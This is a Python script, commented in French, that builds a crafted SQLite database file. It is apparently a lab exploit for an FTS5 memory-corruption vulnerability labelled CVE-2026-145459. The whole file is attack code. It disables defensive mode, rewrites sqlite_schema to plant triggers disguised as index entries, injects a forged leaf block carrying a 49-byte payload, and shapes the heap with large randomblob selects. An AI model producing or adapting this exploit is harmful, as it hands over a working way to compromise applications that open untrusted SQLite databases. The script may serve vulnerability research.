#!/usr/bin/env python3
"""build_acol_db.py - constructeur autonome de la base « aColName » du labo
(gabarit de la base publique acheong08/CVE-2026-145459, reecrit ici).

Derivation du script public artifacts/build_acol2721.py (meme schema, memes
triggers p1/p2 type='index' rootpage=0, meme requete de shaping) ; la feuille
forgee vient du gabarit data/leaf_template.hex + payload (tools/mkpayload.py,
tools/gen_vec1_512.py).  Utilise le CLI sqlite3 3.54.0 du labo ($SQLITE).

usage: build_acol_db.py OUT.db --n480 N --nwarm N --nftc N
                            --content-before N --content-after N
                            --payload-file FILE.hex   (49 octets, mode split)
Aucun test iPhone.
"""
import argparse
import os
import sqlite3
import subprocess
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
from gen_vec1_512 import build_leaf_split  # noqa: E402

SQLITE = os.environ.get("SQLITE") or "/tmp/acolname-lab/work/sqlite3_354"


def run_cli(db, sql):
    p = subprocess.run([SQLITE, str(db)], input=sql, text=True, capture_output=True)
    if p.returncode != 0:
        sys.stderr.write(p.stderr)
        raise SystemExit(f"sqlite3 failed rc={p.returncode}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("--n480", type=int, default=63)
    ap.add_argument("--nwarm", type=int, default=29)
    ap.add_argument("--nftc", type=int, default=32)
    ap.add_argument("--content-before", type=int, default=31)
    ap.add_argument("--content-after", type=int, default=1)
    ap.add_argument("--payload-file", required=True)
    args = ap.parse_args()

    n480, nwarm, nftc = args.n480, args.nwarm, args.nftc
    attacker = bytes.fromhex(Path(args.payload_file).read_text().strip())
    assert len(attacker) == 49, len(attacker)
    filler_body, u_payload = attacker[:30], attacker[30:]
    leaf = build_leaf_split(27, filler_body, u_payload)

    ncol = 7
    col_names = ",".join(f"c{i}" for i in range(ncol))
    tok_vals = ",".join("'tok1'" if i % 2 == 0 else "'tok2'" for i in range(ncol))

    with tempfile.TemporaryDirectory() as td:
        helper = Path(td) / "helper.db"
        run_cli(helper, f""".dbconfig defensive off
CREATE VIRTUAL TABLE ft_prefix USING fts5({col_names},detail=full);
INSERT INTO ft_prefix(rowid,{col_names}) VALUES (1,{tok_vals});
""")
        con = sqlite3.connect(str(helper))
        data_rows = con.execute("SELECT id, quote(block) FROM ft_prefix_data ORDER BY id").fetchall()
        idx_rows = con.execute("SELECT quote(segid), quote(term), quote(pgno) FROM ft_prefix_idx").fetchall()
        content_rows = con.execute(
            "SELECT id," + ",".join(f"quote(c{i})" for i in range(ncol)) + " FROM ft_prefix_content"
        ).fetchall()
        doc_rows = con.execute("SELECT id, quote(sz) FROM ft_prefix_docsize").fetchall()
        con.close()
    healthy_block = next((block for rowid, block in data_rows if rowid == 137438953473), None)
    assert healthy_block

    install = ["DELETE FROM ft_prefix_data;"]
    for rowid, block in data_rows:
        install.append(f"INSERT INTO ft_prefix_data(id,block) VALUES({rowid},{block});")
    install.append("DELETE FROM ft_prefix_idx;")
    for segid, term, pgno in idx_rows:
        install.append(f"INSERT INTO ft_prefix_idx(segid,term,pgno) VALUES({segid},{term},{pgno});")
    install.append("DELETE FROM ft_prefix_content;")
    for r in content_rows:
        install.append("INSERT INTO ft_prefix_content(id," + col_names + ") VALUES(" + ",".join(str(x) for x in r) + ");")
    install.append("DELETE FROM ft_prefix_docsize;")
    for rowid, sz in doc_rows:
        install.append(f"INSERT INTO ft_prefix_docsize(id,sz) VALUES({rowid},{sz});")
    for i in range(nwarm):
        install.append(f"INSERT INTO warm{i}(rowid,a) VALUES(1,'warm');")
    for i in range(nftc):
        install.append(f"INSERT INTO ftc{i}(rowid,a) VALUES(1,'c{i}');")

    cols, ocols, where_conds = [], [], []
    for i in range(nwarm):
        q = f"(SELECT count(*) FROM warm{i} WHERE warm{i} MATCH 'warm')"
        cols.append(q + f" AS w{i}")
        ocols.append(f"o.w{i}")
    cb = min(args.content_before, nftc)
    for i in range(cb):
        cols.append(f"(SELECT a FROM ftc{i} WHERE rowid=1) AS cb{i}")
        ocols.append(f"o.cb{i}")
    for i in range(n480):
        cols.append(f"hex(randomblob(240)) AS s{i}")
        ocols.append(f"o.s{i}")
    ca = min(args.content_after, nftc - cb)
    for i in range(cb, cb + ca):
        cols.append(f"(SELECT a FROM ftc{i} WHERE rowid=1) AS ca{i}")
        ocols.append(f"o.ca{i}")
    shape_inner = "SELECT " + ", ".join(cols)
    sel_cols = ocols + ["ft_prefix.rowid"]
    groom_cols = [f"c{i}" for i in range(len(sel_cols))]
    shape_query = (
        f"INSERT INTO groom({','.join(groom_cols)}) SELECT {','.join(sel_cols)} "
        f"FROM ({shape_inner}) o CROSS JOIN ft_prefix "
        f"WHERE ft_prefix MATCH 'tok*' LIMIT 1;"
    )
    exploit = [
        "UPDATE ft_prefix_data SET block=X'" + leaf.hex() + "' WHERE id=137438953473;",
        shape_query,
        f"UPDATE ft_prefix_data SET block={healthy_block} WHERE id=137438953473;",
        "SELECT RAISE(ABORT,'FTS_SURVIVED');",
    ]
    prep_sql = " ".join(install).replace("'", "''")
    exploit_sql = " ".join(exploit).replace("'", "''")
    groom_ddl = "CREATE TABLE groom(" + ",".join(f"{c} TEXT" for c in groom_cols) + ");"
    warm_ddl = "\n".join(f"CREATE VIRTUAL TABLE warm{i} USING fts5(a);" for i in range(nwarm))
    ftc_ddl = "\n".join(f"CREATE VIRTUAL TABLE ftc{i} USING fts5(a);" for i in range(nftc))
    warm_upd = ",".join(["'ft_prefix'"] + [f"'warm{i}'" for i in range(nwarm)] + [f"'ftc{i}'" for i in range(nftc)])
    warm_del = "\n".join(
        [f"DELETE FROM sqlite_schema WHERE name GLOB 'warm{i}_*';" for i in range(nwarm)]
        + [f"DELETE FROM sqlite_schema WHERE name GLOB 'ftc{i}_*';" for i in range(nftc)]
    )
    sql = f""".dbconfig defensive off
CREATE TABLE t1(a); INSERT INTO t1 VALUES(1);
CREATE TABLE t2(a); INSERT INTO t2 VALUES(1);
CREATE TABLE log(a,b);
{groom_ddl}
{warm_ddl}
{ftc_ddl}
CREATE VIRTUAL TABLE ft_prefix USING fts5({col_names},detail=full);
PRAGMA writable_schema=ON;
UPDATE sqlite_schema SET rootpage=2 WHERE name IN ({warm_upd}) AND type='table';
DELETE FROM sqlite_schema WHERE name GLOB 'ft_prefix_*';
{warm_del}
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','p1','t1',0,'CREATE TRIGGER p1 AFTER INSERT ON t1 BEGIN {prep_sql} END');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','p2','t2',0,'CREATE TRIGGER p2 AFTER INSERT ON t2 BEGIN {exploit_sql} END');
"""
    out = Path(args.out)
    out.unlink(missing_ok=True)
    run_cli(out, sql)
    print(f"wrote {out} ({out.stat().st_size} bytes) n480={n480} nwarm={nwarm} nftc={nftc} "
          f"cb={cb} ca={ca} ncols={len(sel_cols)} payload={len(attacker)}B")


if __name__ == "__main__":
    main()
